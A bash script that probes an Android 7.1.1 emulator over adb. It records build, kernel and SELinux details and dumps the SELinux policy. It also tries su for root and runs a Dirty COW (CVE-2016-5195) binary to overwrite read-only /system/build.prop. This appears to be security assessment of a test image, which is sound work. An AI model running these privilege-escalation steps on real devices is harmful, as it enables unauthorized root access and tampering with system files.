#!/usr/bin/env bash
# Probe the real Android 7.1.1 (API 25) emulator image before designing the app.
# Always exits 0; all findings go to evidence/probe.txt and evidence/policy.bin.
set -uo pipefail
OUT="${PWD}/evidence"
mkdir -p "$OUT"
: > "$OUT/probe.txt"
say() { echo "$@" | tee -a "$OUT/probe.txt"; }
sec() { say ""; say "===== $* ====="; }
sh_() { say "\$ adb shell $*"; adb shell "$*" 2>&1 | tee -a "$OUT/probe.txt"; say "[exit=$?]"; }

cap() { adb shell getprop ro.build.version.release; adb shell getprop ro.build.version.sdk; }

{
sec "identity"
say "release=$(adb shell getprop ro.build.version.release)"
say "sdk=$(adb shell getprop ro.build.version.sdk)"
say "fingerprint=$(adb shell getprop ro.build.fingerprint)"
say "security_patch=$(adb shell getprop ro.build.version.security_patch)"
say "build.type=$(adb shell getprop ro.build.type) debuggable=$(adb shell getprop ro.debuggable)"
say "qemu=$(adb shell getprop ro.kernel.qemu) abi=$(adb shell getprop ro.product.cpu.abi)"
sec "kernel"
adb shell 'uname -a; cat /proc/version' 2>&1 | tee -a "$OUT/probe.txt"
adb shell 'cat /proc/cmdline' 2>&1 | tee -a "$OUT/probe.txt"
sec "selinux"
sh_ 'getenforce'
sh_ 'cat /sys/fs/selinux/enforce /sys/fs/selinux/policyvers /sys/fs/selinux/checkreqprot /sys/fs/selinux/mls'
sh_ 'id'
sec "key files ownership/labels"
sh_ 'ls -laZ /system/xbin/su /system/bin/run-as /system/bin/sh /system/bin/app_process64 /system/bin/toolbox /system/bin/toybox /system/bin/debuggerd /system/bin/installd /system/bin/vold /system/bin/netd /system/bin/healthd /system/bin/logd /system/bin/lmkd /system/bin/sh /system/bin/dalvikvm /system/bin/dumpsys 2>&1'
sec "su from adb shell (shell domain, uid 2000)"
say "--- su with no args (timeout 5) ---"
timeout 5 adb shell '/system/xbin/su 0 0 id' 2>&1 | tee -a "$OUT/probe.txt"; say "[exit=${PIPESTATUS[0]}]"
timeout 5 adb shell '/system/xbin/su 0 0 sh -c "id; getenforce; cat /proc/self/attr/current"' 2>&1 | tee -a "$OUT/probe.txt"; say "[exit=${PIPESTATUS[0]}]"
sec "policy dump"
adb shell 'cat /sys/fs/selinux/policy' > "$OUT/policy.bin" 2>/dev/null
say "policy.bin bytes=$(wc -c < "$OUT/policy.bin")"
gzip -c "$OUT/policy.bin" > "$OUT/policy.bin.gz"
say "policy.bin.gz bytes=$(wc -c < "$OUT/policy.bin.gz")"
sec "mounts"
sh_ 'mount'
sec "Dirty COW kernel probe (shell domain; harmless target /system/build.prop)"
adb shell 'cp /system/build.prop /data/local/tmp/build.prop.orig; chmod 644 /data/local/tmp/build.prop.orig'
adb shell 'printf "DC0WPROBE-CVE-2016-5195" > /data/local/tmp/repl.bin; chmod 644 /data/local/tmp/repl.bin'
adb shell 'chmod 755 /data/local/tmp/dcow_probe_x86_64; ls -la /data/local/tmp'
start=$(date +%s)
timeout 90 adb shell '/data/local/tmp/dcow_probe_x86_64 /system/build.prop 0 /data/local/tmp/repl.bin' 2>&1 | tee -a "$OUT/probe.txt"
say "dcow exit=${PIPESTATUS[0]} elapsed=$(( $(date +%s) - start ))s"
say "--- first bytes of /system/build.prop after probe ---"
adb shell 'head -c 32 /system/build.prop | od -An -c' 2>&1 | tee -a "$OUT/probe.txt"
sec "can write /system/build.prop normally (must fail: ro + no write)"
adb shell 'echo test >> /system/build.prop' 2>&1 | tee -a "$OUT/probe.txt"
sec "done"
} 2>&1 | tail -5
# preserve full captured text
cp -f "$OUT/probe.txt" "$OUT/probe.txt" 2>/dev/null || true
echo "probe finished"
exit 0
